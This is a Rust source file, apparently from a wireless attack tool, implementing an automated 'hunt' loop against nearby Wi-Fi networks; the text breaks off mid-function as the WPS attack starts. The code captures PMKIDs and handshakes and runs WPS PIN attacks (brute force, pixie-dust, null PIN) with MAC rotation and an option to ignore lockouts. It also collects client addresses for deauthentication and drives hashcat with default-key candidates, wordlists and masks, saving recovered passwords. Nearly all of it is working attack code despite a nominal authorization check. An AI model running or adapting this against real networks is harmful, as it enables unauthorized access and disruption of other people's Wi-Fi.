use atlas_core::{
    router_algorithms, ssid_key_candidates, Authorization, AuthorizationBasis, MacAddr,
};
use std::collections::{HashMap, HashSet, VecDeque};
use std::error::Error;
use std::fs::{self, OpenOptions};
use std::io::Write as _;
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use wifikit::adapter::{AdapterManager, AdapterRole};
use wifikit::attacks::dos::{DosAttack, DosParams, DosType};
use wifikit::attacks::pmkid::{filter_eligible_targets, PmkidAttack, PmkidParams};
use wifikit::attacks::wps::{filter_wps_targets, WpsAttack, WpsAttackType, WpsParams, WpsStatus};
use wifikit::core::adapter::scan_adapters;
use wifikit::engine::export::{format_hc22000_eapol, format_hc22000_pmkid};
use wifikit::pipeline::FrameGate;
use wifikit::protocol::eapol::HandshakeQuality;
use wifikit::scanner::{ScanConfig, Scanner};
use wifikit::core::MacAddress;
use wifikit::store::ap::WpsState as WkWpsState;
use wifikit::store::{Ap as WkAp, FrameStore, Station};

#[derive(Debug, Clone)]
pub struct HuntOptions {
    pub authorized: bool,
    pub scope: String,
    pub written_permission: bool,
    pub output: PathBuf,
    pub scan_seconds: u64,
    pub dwell_ms: u64,
    pub channels: Option<String>,
    pub target: Option<String>,
    pub target_channel: Option<u8>,
    pub target_ssid: Option<String>,
    pub exclude: Vec<String>,
    pub max_rounds: u64,
    pub pmkid_timeout_secs: u64,
    pub wps_timeout_secs: u64,
    pub wps_mode: String,
    pub wps_pin: Option<String>,
    pub wps_max_attempts: u32,
    pub wps_start_pin: Option<String>,
    pub wps_attempt_delay_ms: u64,
    pub wps_lockout_secs: u64,
    pub wps_rotate_mac: bool,
    pub wps_eap_timeout_ms: u64,
    pub deauth_seconds: u64,
    pub deauth_settle_secs: u64,
    pub deauth_clients: Vec<String>,
    pub skip_pmkid: bool,
    pub skip_wps: bool,
    pub skip_deauth: bool,
    pub wordlists: Vec<PathBuf>,
    pub include_hashes: Vec<PathBuf>,
    pub ssid_key_files: Vec<PathBuf>,
    pub masks: Vec<String>,
    pub unattended: bool,
}

fn load_ssid_keys(files: &[PathBuf], ssid: &str) -> Vec<String> {
    let mut keys = Vec::new();
    for file in files {
        let Ok(text) = fs::read_to_string(file) else {
            continue;
        };
        for line in text.lines() {
            let line = line.trim();
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            let mut parts = line.splitn(2, ['\t', '|', ';', ',']);
            let Some(name) = parts.next() else { continue };
            let Some(key) = parts.next() else { continue };
            let name = name.trim();
            let key = key.trim();
            if name.eq_ignore_ascii_case(ssid) && (8..=63).contains(&key.len()) {
                keys.push(key.to_string());
            }
        }
    }
    keys
}

#[derive(Default)]
struct HuntStatus {
    round: u64,
    phase: String,
    aps: Vec<WkAp>,
    selected: usize,
    selected_bssids: Vec<[u8; 6]>,
    hash_count: usize,
    pcap_frames: u64,
    pcap_bytes: u64,
    pmkid_captured: u32,
    pmkid_failed: u32,
    pmkid_no_pmkid: u32,
    wps_targets: usize,
    wps_success: u32,
    deauth_done: usize,
    deauth_total: usize,
    deauth_enabled: bool,
    cracking_enabled: bool,
    hashcat_wordlist: Option<String>,
    hashcat_running: bool,
    hashcat_started_unix: Option<u64>,
    found: Vec<(String, String, String)>,
}

fn read_control(path: &Path) -> (bool, bool, Vec<String>) {
    let Ok(bytes) = fs::read(path) else {
        return (true, true, Vec::new());
    };
    let Ok(value) = serde_json::from_slice::<serde_json::Value>(&bytes) else {
        return (true, true, Vec::new());
    };
    let deauth = value
        .get("deauth_enabled")
        .and_then(|v| v.as_bool())
        .unwrap_or(true);
    let cracking = value
        .get("cracking_enabled")
        .and_then(|v| v.as_bool())
        .unwrap_or(true);
    let excluded = value
        .get("excluded")
        .and_then(|v| v.as_array())
        .map(|items| {
            items
                .iter()
                .filter_map(|item| item.as_str().map(str::to_string))
                .collect()
        })
        .unwrap_or_default();
    (deauth, cracking, excluded)
}

fn write_state(
    output: &Path,
    scope: &str,
    adapter: &str,
    excluded: &[String],
    status: &HuntStatus,
) {
    let networks: Vec<_> = status
        .aps
        .iter()
        .map(|ap| {
            let mapped = crate::auto::map_ap(ap);
            let mut value = serde_json::to_value(&mapped).unwrap_or_else(|_| serde_json::json!({}));
            if let Some(object) = value.as_object_mut() {
                let bssid = MacAddr::new(ap.bssid.0);
                let hints = router_algorithms(&ap.ssid, &bssid);
                let candidate_count = ssid_key_candidates(&ap.ssid, &bssid).len();
                let has_handshake = ap.handshake_quality != HandshakeQuality::None || ap.has_pmkid;
                let excluded_match = excluded.iter().any(|item| {
                    let value = item.trim().to_lowercase();
                    value == ap.ssid.to_lowercase() || value == ap.bssid.to_string().to_lowercase()
                });
                object.insert("algorithm_hints".to_string(), serde_json::json!(hints));
                object.insert(
                    "candidate_count".to_string(),
                    serde_json::json!(candidate_count),
                );
                object.insert(
                    "has_handshake".to_string(),
                    serde_json::json!(has_handshake),
                );
                object.insert(
                    "handshake_quality".to_string(),
                    serde_json::json!(ap.handshake_quality.name()),
                );
                object.insert("has_pmkid".to_string(), serde_json::json!(ap.has_pmkid));
                object.insert("is_excluded".to_string(), serde_json::json!(excluded_match));
                object.insert(
                    "is_selected".to_string(),
                    serde_json::json!(status.selected_bssids.contains(&ap.bssid.0)),
                );
            }
            value
        })
        .collect();
    let found: Vec<_> = status
        .found
        .iter()
        .map(|(ssid, bssid, password)| {
            serde_json::json!({"ssid": ssid, "bssid": bssid, "password": password})
        })
        .collect();
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|duration| duration.as_secs())
        .unwrap_or(0);
    let value = serde_json::json!({
        "updated_at_unix": now,
        "scope": scope,
        "adapter": adapter,
        "excluded": excluded,
        "round": status.round,
        "phase": status.phase,
        "networks": networks,
        "network_count": status.aps.len(),
        "selected_count": status.selected,
        "hash_count": status.hash_count,
        "pcap_frames": status.pcap_frames,
        "pcap_bytes": status.pcap_bytes,
        "pmkid_captured": status.pmkid_captured,
        "pmkid_failed": status.pmkid_failed,
        "pmkid_no_pmkid": status.pmkid_no_pmkid,
        "wps_targets": status.wps_targets,
        "wps_success": status.wps_success,
        "deauth_done": status.deauth_done,
        "deauth_total": status.deauth_total,
        "deauth_enabled": status.deauth_enabled,
        "cracking_enabled": status.cracking_enabled,
        "hashcat_wordlist": status.hashcat_wordlist,
        "hashcat_running": status.hashcat_running,
        "hashcat_started_unix": status.hashcat_started_unix,
        "found": found,
    });
    if let Ok(text) = serde_json::to_string(&value) {
        let tmp = output.join("state.json.tmp");
        if fs::write(&tmp, text).is_ok() {
            let _ = fs::rename(&tmp, output.join("state.json"));
        }
    }
}

fn parse_bssid(text: &str) -> Option<MacAddress> {
    let parts: Vec<&str> = text.trim().split([':', '-']).collect();
    if parts.len() != 6 {
        return None;
    }
    let mut bytes = [0u8; 6];
    for (index, part) in parts.iter().enumerate() {
        bytes[index] = u8::from_str_radix(part, 16).ok()?;
    }
    Some(MacAddress::new(bytes))
}


fn mac_hex(mac: &[u8]) -> String {
    mac.iter().map(|b| format!("{b:02x}")).collect()
}

fn harvest_clients_from_pcap(path: &Path, our_mac: &MacAddress) -> HashMap<String, Vec<MacAddress>> {
    let mut out: HashMap<String, Vec<MacAddress>> = HashMap::new();
    let Ok(bytes) = fs::read(path) else { return out; };
    if bytes.len() < 24 { return out; }
    let magic = &bytes[0..4];
    let (be, _ns) = match magic {
        [0xD4, 0xC3, 0xB2, 0xA1] => (false, false),
        [0xA1, 0xB2, 0xC3, 0xD4] => (true, false),
        [0x4D, 0x3C, 0xB2, 0xA1] => (false, true),
        [0xA1, 0xB2, 0x3C, 0x4D] => (true, true),
        _ => return out,
    };
    let rd32 = |off: usize| -> u32 {
        let c = &bytes[off..off + 4];
        if be { u32::from_be_bytes([c[0], c[1], c[2], c[3]]) } else { u32::from_le_bytes([c[0], c[1], c[2], c[3]]) }
    };
    let link = rd32(20) & 0xffff;
    let our = mac_hex(our_mac.as_bytes());
    let mut off = 24usize;
    let mut seen: HashSet<(String, String)> = HashSet::new();
    while off + 16 <= bytes.len() {
        let incl = rd32(off + 8) as usize;
        let start = off + 16;
        let Some(end) = start.checked_add(incl).filter(|e| *e <= bytes.len()) else { break; };
        let pkt = &bytes[start..end];
        off = end;
        let frame = if link == 127 {
            if pkt.len() < 4 { continue; }
            let rt = u16::from_le_bytes([pkt[2], pkt[3]]) as usize;
            if pkt.len() < rt { continue; }
            &pkt[rt..]
        } else if link == 105 {
            pkt
        } else { continue; };
        if frame.len() < 24 { continue; }
        let fc0 = frame[0];
        let fc1 = frame[1];
        if ((fc0 >> 2) & 3) != 2 { continue; }
        let tods = (fc1 & 1) != 0;
        let fromds = (fc1 & 2) != 0;
        let (b, c) = if tods && !fromds {
            (mac_hex(&frame[4..10]), mac_hex(&frame[10..16]))
        } else if fromds && !tods {
            (mac_hex(&frame[10..16]), mac_hex(&frame[4..10]))
        } else { continue; };
        if c == our || c == b || c.starts_with("01") || c.starts_with("33") || c == "ffffffffffff" { continue; }
        if !seen.insert((b.clone(), c.clone())) { continue; }
        let mut mac_bytes = [0u8; 6];
        let mut ok = true;
        for i in 0..6 {
            match u8::from_str_radix(&c[i * 2..i * 2 + 2], 16) {
                Ok(v) => mac_bytes[i] = v,
                Err(_) => { ok = false; break; }
            }
        }
        if ok {
            out.entry(b).or_default().push(MacAddress::new(mac_bytes));
        }
    }
    out
}

fn matches_target(ap: &WkAp, target: &str) -> bool {
    let trimmed = target.trim();
    ap.ssid.eq_ignore_ascii_case(trimmed) || ap.bssid.to_string().eq_ignore_ascii_case(trimmed)
}

fn hex_decode_ascii(text: &str) -> String {
    let mut bytes = Vec::with_capacity(text.len() / 2);
    let chars: Vec<char> = text.chars().collect();
    for pair in chars.chunks(2) {
        if pair.len() == 2 {
            if let Ok(byte) = u8::from_str_radix(&format!("{}{}", pair[0], pair[1]), 16) {
                bytes.push(byte);
            }
        }
    }
    String::from_utf8_lossy(&bytes).to_string()
}

fn append_log(path: &Path, line: &str) {
    if let Ok(mut file) = OpenOptions::new().create(true).append(true).open(path) {
        let _ = writeln!(file, "{line}");
    }
}

fn write_found(output: &Path, matches: &[(String, String, String)]) -> Result<(), Box<dyn Error>> {
    let mut text = String::new();
    for (ssid, bssid, password) in matches {
        text.push_str(&format!(
            "ssid={ssid}\nbssid={bssid}\npassword={password}\n---\n"
        ));
    }
    fs::write(output.join("FOUND.txt"), &text)?;
    println!("== FOUND ==");
    for (ssid, bssid, password) in matches {
        println!("  SSID={ssid} BSSID={bssid} PASSWORD={password}");
    }
    Ok(())
}

fn collect_hash_lines(
    store: &FrameStore,
    lines: &mut HashSet<String>,
    pmkid_lines: &mut HashSet<String>,
) {
    let handshakes = store.with_capture_db_read(|db| db.handshakes().to_vec());
    for handshake in &handshakes {
        if let Some(pmkid) = &handshake.pmkid {
            lines.insert(format_hc22000_pmkid(
                pmkid,
                handshake.ap_mac.as_bytes(),
                handshake.sta_mac.as_bytes(),
                &handshake.ssid,
            ));
        }
        if let Some(line) = format_hc22000_eapol(handshake) {
            lines.insert(line);
        }
    }
    let _ = pmkid_lines;
}


fn hashcat_device_args() -> Vec<&'static str> {
    if cfg!(target_os = "macos") {
        vec!["-d", "1"]
    } else {
        Vec::new()
    }
}

fn clean_hash_file(hash_file: &Path, potfile: &Path) -> usize {
    let mut removed = 0usize;
    for _ in 0..64 {
        let output = Command::new("hashcat")
            .args(["-m", "22000", "--show", "--potfile-path"])
            .arg(potfile)
            .arg(hash_file)
            .output();
        let Ok(output) = output else { break };
        let text = format!(
            "{}{}",
            String::from_utf8_lossy(&output.stderr),
            String::from_utf8_lossy(&output.stdout)
        );
        let line_no = text
            .split(" on line ")
            .nth(1)
            .and_then(|rest| rest.split(|c: char| !c.is_ascii_digit()).next())
            .and_then(|digits| digits.parse::<usize>().ok());
        let Some(line_no) = line_no else { break };
        let Ok(contents) = fs::read_to_string(hash_file) else { break };
        let lines: Vec<&str> = contents.lines().collect();
        if line_no == 0 || line_no > lines.len() {
            break;
        }
        let mut kept = Vec::with_capacity(lines.len() - 1);
        for (index, line) in lines.into_iter().enumerate() {
            if index + 1 != line_no {
                kept.push(line);
            }
        }
        let _ = fs::write(hash_file, format!("{}\n", kept.join("\n")));
        removed += 1;
    }
    removed
}

fn shown_matches(hash_file: &Path, potfile: &Path) -> Vec<(String, String, String)> {
    let show = Command::new("hashcat")
        .args(["-m", "22000", "--show", "--potfile-path"])
        .arg(potfile)
        .arg(hash_file)
        .output();
    if let Ok(show) = show {
        let text = String::from_utf8_lossy(&show.stdout);
        let mut found = Vec::new();
        for line in text.lines() {
            if let Some((hash, password)) = line.rsplit_once(':') {
                let fields: Vec<&str> = hash.split('*').collect();
                if fields.len() >= 6 {
                    let bssid = fields[3].to_uppercase();
                    let ssid = hex_decode_ascii(fields[5]);
                    found.push((ssid, bssid, password.to_string()));
                }
            }
        }
        return found;
    }
    Vec::new()
}

fn run_candidates(
    output: &Path,
    hash_file: &Path,
    candidates_file: &Path,
    potfile: &Path,
) -> Vec<(String, String, String)> {
    let mut cmd = Command::new("hashcat");
    cmd.args(hashcat_device_args())
        .args(["-m", "22000", "-a", "0", "--quiet", "--potfile-path"])
        .arg(potfile)
        .arg(hash_file)
        .arg(candidates_file);
    let status = cmd
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .status();
    append_log(
        &output.join("hashcat.log"),
        &format!("candidates => {:?}", status),
    );
    shown_matches(hash_file, potfile)
}

fn process_alive(pid: u32) -> bool {
    #[cfg(unix)]
    {
        Command::new("kill")
            .args(["-0", &pid.to_string()])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .map(|status| status.success())
            .unwrap_or(false)
    }
    #[cfg(windows)]
    {
        let _ = pid;
        true
    }
}

fn kill_process(pid: u32) {
    #[cfg(unix)]
    {
        let _ = Command::new("kill").arg(pid.to_string()).status();
    }
    #[cfg(windows)]
    {
        let _ = Command::new("taskkill")
            .args(["/PID", &pid.to_string(), "/T", "/F"])
            .status();
    }
}

fn spawn_hashcat_watcher(pid: u32, control_path: PathBuf) {
    thread::spawn(move || loop {
        thread::sleep(Duration::from_millis(500));
        if !process_alive(pid) {
            break;
        }
        if !read_control(&control_path).1 {
            kill_process(pid);
            break;
        }
    });
}

#[derive(Clone, Debug)]
enum CrackJob {
    Wordlist(PathBuf),
    Mask(String),
}

impl CrackJob {
    fn label(&self) -> String {
        match self {
            CrackJob::Wordlist(p) => p.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_else(|| p.display().to_string()),
            CrackJob::Mask(m) => format!("mask:{m}"),
        }
    }
}

fn spawn_crack_job(
    output: &Path,
    hash_file: &Path,
    job: &CrackJob,
    potfile: &Path,
    control_path: &Path,
) -> Option<Child> {
    let mut cmd = Command::new("hashcat");
    cmd.args(hashcat_device_args())
        .args(["-m", "22000", "--quiet", "--potfile-path"])
        .arg(potfile)
        .arg(hash_file);
    match job {
        CrackJob::Wordlist(wordlist) => {
            if !wordlist.exists() { return None; }
            cmd.args(["-a", "0"]).arg(wordlist);
        }
        CrackJob::Mask(mask) => {
            cmd.args(["-a", "3", mask]);
        }
    }
    let child = cmd.stdout(Stdio::null()).stderr(Stdio::null()).spawn().ok()?;
    spawn_hashcat_watcher(child.id(), control_path.to_path_buf());
    append_log(&output.join("hashcat.log"), &format!("started async job {}", job.label()));
    Some(child)
}

pub fn run(opts: HuntOptions) -> Result<(), Box<dyn Error>> {
    let basis = if opts.written_permission {
        AuthorizationBasis::WrittenPermission
    } else {
        AuthorizationBasis::Owned
    };
    let authorization = Authorization::new(opts.scope.clone(), basis, opts.authorized);
    authorization.assert_authorized()?;
    fs::create_dir_all(&opts.output)?;
    let log_path = opts.output.join("hunt.log");

    println!("== HUNT loop: persistent directed attack ==");
    let adapters = scan_adapters()?;
    if adapters.is_empty() {
        return Err("no supported USB Wi-Fi adapter found".into());
    }
    let wanted = adapters
        .iter()
        .position(|adapter| adapter.vid == 0x2357 && adapter.pid == 0x012D)
        .unwrap_or(0);
    let chosen = adapters[wanted].clone();
    println!(
        "Adapter: {} (VID={:#06x} PID={:#06x} chip={} bus={} addr={})",
        chosen.name, chosen.vid, chosen.pid, chosen.chip, chosen.bus, chosen.address
    );
    let mut manager = AdapterManager::new();
    manager.scan_usb()?;
    let idx = manager
        .adapters()
        .find(|(_, info, _, _)| info.bus == chosen.bus && info.address == chosen.address)
        .map(|(index, _, _, _)| index)
        .unwrap_or(0);

    let store = FrameStore::new();
    let pcap_path = opts.output.join("hunt-capture.pcap");
    let gate = FrameGate::new(store.clone(), Some(pcap_path.clone()));
    let shared = manager.open_adapter(idx, gate.clone(), store.clone(), |status| {
        println!("  [driver] {status}");
    })?;
    manager.assign_role(idx, AdapterRole::Scanner);
    println!("Adapter ready in monitor mode. MAC={}", shared.mac());

    let config = ScanConfig {
        dwell_time: Duration::from_millis(opts.dwell_ms.max(50)),
        num_rounds: 0,
        scan_2ghz: true,
        scan_5ghz: true,
        scan_6ghz: false,
        active: true,
        custom_channels: opts.channels.as_ref().map(|list| {
            list.split(',')
                .filter_map(|part| part.trim().parse::<u8>().ok())
                .collect::<Vec<u8>>()
        }).filter(|list| !list.is_empty()),
        channel_settle: Duration::from_millis(5),
    };
    let scanner = Arc::new(Scanner::new(config));
    let scanner_thread = {
        let scanner = Arc::clone(&scanner);
        let shared = shared.clone();
        let store = store.clone();
        thread::spawn(move || scanner.run(&shared, &store))
    };
    if opts.scan_seconds > 0 {
        println!("Warming up scan for {}s...", opts.scan_seconds);
        thread::sleep(Duration::from_secs(opts.scan_seconds));
    }

    let mut wordlists: Vec<PathBuf> = opts.wordlists.clone();
    let mut ssid_key_files: Vec<PathBuf> = opts.ssid_key_files.clone();
    let mut masks: Vec<String> = opts.masks.clone();
    let mut auto_wordlists: Vec<PathBuf> = Vec::new();
    if opts.unattended {
        if let Ok(home) = std::env::var("HOME") {
            let data_dir = PathBuf::from(&home).join(".atlas/data");
            if let Ok(entries) = fs::read_dir(&data_dir) {
                for entry in entries.flatten() {
                    let path = entry.path();
                    if !path.is_file() { continue; }
                    let name = path.file_name().map(|n| n.to_string_lossy().to_lowercase()).unwrap_or_default();
                    if name.ends_with(".txt") && (name.contains("rockyou") || name.contains("top100") || name.contains("top1m") || name.contains("weakpass") || name.contains("wpasec") || name.contains("password")) {
                        auto_wordlists.push(path);
                    }
                }
            }
            for candidate in [data_dir.join("ssid-keys.tsv"), data_dir.join("ssid-keys.sample.tsv"), PathBuf::from("data/ssid-keys.tsv")] {
                if candidate.exists() && !ssid_key_files.contains(&candidate) {
                    ssid_key_files.push(candidate);
                }
            }
        }
        auto_wordlists.sort();
        for path in auto_wordlists {
            if !wordlists.contains(&path) { wordlists.push(path); }
        }
        if masks.is_empty() {
            masks = vec![
                "?d?d?d?d?d?d?d?d".to_string(),
                "6?d?d?d?d?d?d?d?d".to_string(),
                "7?d?d?d?d?d?d?d?d".to_string(),
                "9?d?d?d?d?d?d?d?d".to_string(),
                "?d?d?d?d?d?d?d?d?d".to_string(),
            ];
        }
        println!("Unattended strategy: {} wordlist(s), {} mask(s), {} ssid-key file(s)", wordlists.len(), masks.len(), ssid_key_files.len());
    }

    let mut all_hash_lines: HashSet<String> = HashSet::new();
    for path in &opts.include_hashes {
        if let Ok(text) = fs::read_to_string(path) {
            for line in text.lines() {
                if line.starts_with("WPA*") {
                    all_hash_lines.insert(line.trim().to_string());
                }
            }
            println!("Loaded hashes from {}", path.display());
        }
    }
    let potfile = opts.output.join("hunt.pot");
    let hash_file = opts.output.join("hunt.hc22000");
    let candidates_file = opts.output.join("candidates.txt");
    let control_path = opts.output.join("control.json");
    let mut crack_jobs: VecDeque<CrackJob> = VecDeque::new();
    for path in &wordlists {
        if path.exists() { crack_jobs.push_back(CrackJob::Wordlist(path.clone())); }
    }
    for mask in &masks {
        crack_jobs.push_back(CrackJob::Mask(mask.clone()));
    }
    let mut wps_cooldown_until: HashMap<[u8; 6], Instant> = HashMap::new();
    let mut wps_cooldown_meta: HashMap<[u8; 6], (u64, String)> = HashMap::new();
    let cooldowns_path = opts.output.join("wps-cooldowns.json");
    if let Ok(text) = fs::read_to_string(&cooldowns_path) {
        if let Ok(value) = serde_json::from_str::<serde_json::Value>(&text) {
            if let Some(obj) = value.as_object() {
                let now_unix = SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0);
                for (hex, entry) in obj {
                    let until = entry.get("until_unix").and_then(|v| v.as_u64()).unwrap_or(0);
                    if until <= now_unix { continue; }
                    let reason = entry.get("reason").and_then(|v| v.as_str()).unwrap_or("").to_string();
                    let mut bytes = [0u8; 6];
                    let mut ok = hex.len() == 12;
                    if ok {
                        for i in 0..6 {
                            if let Ok(v) = u8::from_str_radix(&hex[i*2..i*2+2], 16) { bytes[i] = v; } else { ok = false; break; }
                        }
                    }
                    if ok {
                        wps_cooldown_until.insert(bytes, Instant::now() + Duration::from_secs(until - now_unix));
                        wps_cooldown_meta.insert(bytes, (until, reason));
                    }
                }
            }
        }
    }
    let wps_lockout_duration = Duration::from_secs(if opts.unattended { opts.wps_lockout_secs.max(1900) } else { opts.wps_lockout_secs });
    if !control_path.exists() {
        let initial = serde_json::json!({
            "deauth_enabled": true,
            "cracking_enabled": true,
            "excluded": opts.exclude,
        });
        fs::write(&control_path, serde_json::to_vec(&initial)?)?;
    }
    let mut effective_excludes = opts.exclude.clone();
    let mut round: u64 = 0;
    let mut found: Option<Vec<(String, String, String)>> = None;
    let mut hashcat_job: Option<Child> = None;
    let adapter_name = chosen.name.to_string();
    let mut status = HuntStatus {
        hash_count: all_hash_lines.len(),
        deauth_enabled: true,
        cracking_enabled: true,
        ..HuntStatus::default()
    };

    while opts.max_rounds == 0 || round < opts.max_rounds {
        round += 1;
        status.round = round;
        println!("\n===== HUNT ROUND {round} =====");
        let (deauth_enabled, cracking_enabled, control_excludes) = read_control(&control_path);
        effective_excludes.clear();
        effective_excludes.extend(opts.exclude.iter().cloned());
        for item in control_excludes {
            if !effective_excludes.contains(&item) {
                effective_excludes.push(item);
            }
        }
        status.deauth_enabled = deauth_enabled;
        status.cracking_enabled = cracking_enabled;
        if !cracking_enabled {
            if let Some(mut child) = hashcat_job.take() {
                let _ = child.kill();
                let _ = child.wait();
                append_log(
                    &log_path,
                    &format!("round {round}: hashcat stopped by control"),
                );
            }
            status.hashcat_running = false;
            status.hashcat_started_unix = None;
        }
        if let Some(child) = hashcat_job.as_mut() {
            match child.try_wait() {
                Ok(Some(exit_status)) => {
                    println!("Async hashcat finished: {exit_status}");
                    hashcat_job = None;
                    status.hashcat_running = false;
                    status.hashcat_started_unix = None;
                    let matches = shown_matches(&hash_file, &potfile);
                    if !matches.is_empty() {
                        write_found(&opts.output, &matches)?;
                        status.found = matches.clone();
                        status.phase = "found".to_string();
                        write_state(
                            &opts.output,
                            &opts.scope,
                            &adapter_name,
                            &effective_excludes,
                            &status,
                        );
                        found = Some(matches);
                        append_log(&log_path, &format!("round {round} FOUND"));
                        break;
                    }
                    write_state(
                        &opts.output,
                        &opts.scope,
                        &adapter_name,
                        &effective_excludes,
                        &status,
                    );
                }
                Ok(None) => println!("Async hashcat still running; continuing live attacks"),
                Err(error) => {
                    println!("Async hashcat wait error: {error}");
                    hashcat_job = None;
                    status.hashcat_running = false;
                    status.hashcat_started_unix = None;
                }
            }
        }
        append_log(&log_path, &format!("round {round} start"));
        let mut aps: Vec<WkAp> = store.get_aps().into_values().collect();
        aps.sort_by_key(|ap| std::cmp::Reverse(ap.rssi));
        let mut selected_aps: Vec<WkAp> = if let Some(target) = &opts.target {
            aps.iter()
                .filter(|ap| matches_target(ap, target))
                .cloned()
                .collect()
        } else {
            aps.clone()
        };
        if !effective_excludes.is_empty() {
            selected_aps.retain(|ap| {
                !effective_excludes
                    .iter()
                    .any(|excluded| matches_target(ap, excluded))
            });
        }
        if selected_aps.is_empty() {
            if let (Some(target), Some(channel)) = (&opts.target, opts.target_channel) {
                if let Some(bssid) = parse_bssid(target) {
                    let ssid = opts.target_ssid.clone().unwrap_or_default();
                    let mut blind = WkAp::new_blind_target(bssid, ssid, channel);
                    blind.rssi = -40;
                    blind.wps_state = WkWpsState::Configured;
                    blind.wps_version = 0x10;
                    blind.security = wifikit::protocol::ieee80211::Security::Wpa2;
                    blind.capability = 0x0431;
                    blind.supported_rates = vec![0x82, 0x84, 0x8b, 0x96, 0x0c, 0x12, 0x18, 0x24];
                    selected_aps.push(blind);
                }
            }
        }
        println!(
            "Networks seen={} selected={} excluded={} frames={}",
            aps.len(),
            selected_aps.len(),
            effective_excludes.len(),
            store.frame_count()
        );
        status.aps = aps.clone();
        status.selected = selected_aps.len();
        status.selected_bssids = selected_aps.iter().map(|ap| ap.bssid.0).collect();
        status.hash_count = all_hash_lines.len();
        status.pcap_frames = gate.stats().pcap_frames_written;
        status.pcap_bytes = gate.stats().pcap_bytes_written;
        status.phase = "pmkid".to_string();
        status.deauth_done = 0;
        status.deauth_total = selected_aps.len();
        status.hashcat_running = hashcat_job.is_some();
        write_state(
            &opts.output,
            &opts.scope,
            &adapter_name,
            &effective_excludes,
            &status,
        );
        append_log(
            &log_path,
            &format!(
                "round {round}: networks={} selected={} hashes={}",
                aps.len(),
                selected_aps.len(),
                all_hash_lines.len()
            ),
        );

        // Generate router-specific / public default-key candidates for every visible AP.
        let mut candidates: Vec<String> = Vec::new();
        let mut seen_candidates: HashSet<String> = HashSet::new();
        for ap in &aps {
            let bssid = MacAddr::new(ap.bssid.0);
            for candidate in ssid_key_candidates(&ap.ssid, &bssid) {
                if seen_candidates.insert(candidate.clone()) {
                    candidates.push(candidate);
                }
            }
            for candidate in load_ssid_keys(&ssid_key_files, &ap.ssid) {
                if seen_candidates.insert(candidate.clone()) {
                    candidates.push(candidate);
                }
            }
        }
        if let Ok(mut file) = fs::File::create(&candidates_file) {
            for candidate in &candidates {
                let _ = writeln!(file, "{candidate}");
            }
        }
        println!(
            "Generated {} default/router key candidates",
            candidates.len()
        );

        if !opts.skip_pmkid {
            let params = PmkidParams {
                attack_all: true,
                rssi_min_dbm: -95,
                output_prefix: opts.output.join("hunt_pmkid").to_string_lossy().to_string(),
                ..PmkidParams::default()
            };
            let targets = filter_eligible_targets(&selected_aps, &params);
            println!("PMKID targets: {}", targets.len());
            if !targets.is_empty() {
                let attack = PmkidAttack::new(params);
                attack.start(shared.clone(), targets);
                let deadline = Instant::now() + Duration::from_secs(opts.pmkid_timeout_secs.max(1));
                while !attack.is_done() && Instant::now() < deadline {
                    thread::sleep(Duration::from_millis(200));
                }
                if !attack.is_done() {
                    attack.signal_stop();
                    for _ in 0..25 {
                        if attack.is_done() {
                            break;
                        }
                        thread::sleep(Duration::from_millis(100));
                    }
                }
                let info = attack.info();
                println!(
                    "PMKID captured={} failed={} no_pmkid={}",
                    info.pmkids_captured, info.pmkids_failed, info.aps_no_pmkid
                );
                status.pmkid_captured = info.pmkids_captured;
                status.pmkid_failed = info.pmkids_failed;
                status.pmkid_no_pmkid = info.aps_no_pmkid;
                status.phase = "wps".to_string();
                status.pcap_frames = gate.stats().pcap_frames_written;
                status.pcap_bytes = gate.stats().pcap_bytes_written;
                write_state(
                    &opts.output,
                    &opts.scope,
                    &adapter_name,
                    &effective_excludes,
                    &status,
                );
                append_log(
                    &log_path,
                    &format!(
                        "round {round}: PMKID captured={} failed={} no_pmkid={}",
                        info.pmkids_captured, info.pmkids_failed, info.aps_no_pmkid
                    ),
                );
                for result in &info.results {
                    if let Some(pmkid) = result.pmkid {
                        all_hash_lines.insert(format_hc22000_pmkid(
                            &pmkid,
                            result.bssid.as_bytes(),
                            shared.mac().as_bytes(),
                            &result.ssid,
                        ));
                    }
                }
                status.hash_count = all_hash_lines.len();
                shared.unlock_channel();
            }
        }

        if !opts.skip_wps {
            let attack_type = match opts.wps_mode.to_ascii_lowercase().as_str() {
                "pixie" | "pixie-dust" => WpsAttackType::PixieDust,
                "brute" | "brute-force" => WpsAttackType::BruteForce,
                "computed" | "computed-pin" => WpsAttackType::ComputedPin,
                "null" | "null-pin" => WpsAttackType::NullPin,
                "enrollee" | "offline-pin" => WpsAttackType::OfflinePin,
                _ => WpsAttackType::Auto,
            };
            let params = WpsParams {
                attack_type,
                single_pin: opts.wps_pin.clone(),
                eap_timeout: Duration::from_millis(opts.wps_eap_timeout_ms.max(200)),
                max_attempts: opts.wps_max_attempts,
                start_pin: opts.wps_start_pin.clone(),
                delay_between_attempts: Duration::from_millis(opts.wps_attempt_delay_ms),
                lockout_delay: Duration::from_secs(opts.wps_lockout_secs),
                rotate_mac: opts.wps_rotate_mac,
                ..WpsParams::default()
            };
            let cooldown_now = Instant::now();
            let mut wps_candidates = selected_aps.clone();
            if std::env::var("ATLAS_WPS_INCLUDE_LOCKED").is_ok() {
                for ap in &mut wps_candidates { ap.wps_locked = false; }
            }
            let raw_targets: Vec<WkAp> = filter_wps_targets(&wps_candidates, -95)
                .into_iter()
                .filter(|ap| {
                    wps_cooldown_until
                        .get(&ap.bssid.0)
                        .map(|until| cooldown_now >= *until)
                        .unwrap_or(true)
                })
                .collect();
            let mut seen_radios: HashSet<[u8; 5]> = HashSet::new();
            let mut targets = Vec::new();
            for ap in raw_targets {
                let mut radio = [0u8; 5];
                radio.copy_from_slice(&ap.bssid.0[1..6]);
                if seen_radios.insert(radio) {
                    targets.push(ap);
                }
            }
            println!("WPS targets: {}", targets.len());
            status.wps_targets = targets.len();
            status.phase = "wps".to_string();
            write_state(
                &opts.output,
                &opts.scope,
                &adapter_name,
                &effective_excludes,
                &status,
            );
            if !targets.is_empty() {
                let attack = WpsAttack::new(params);
                attack.start(shared.clone(), targets);
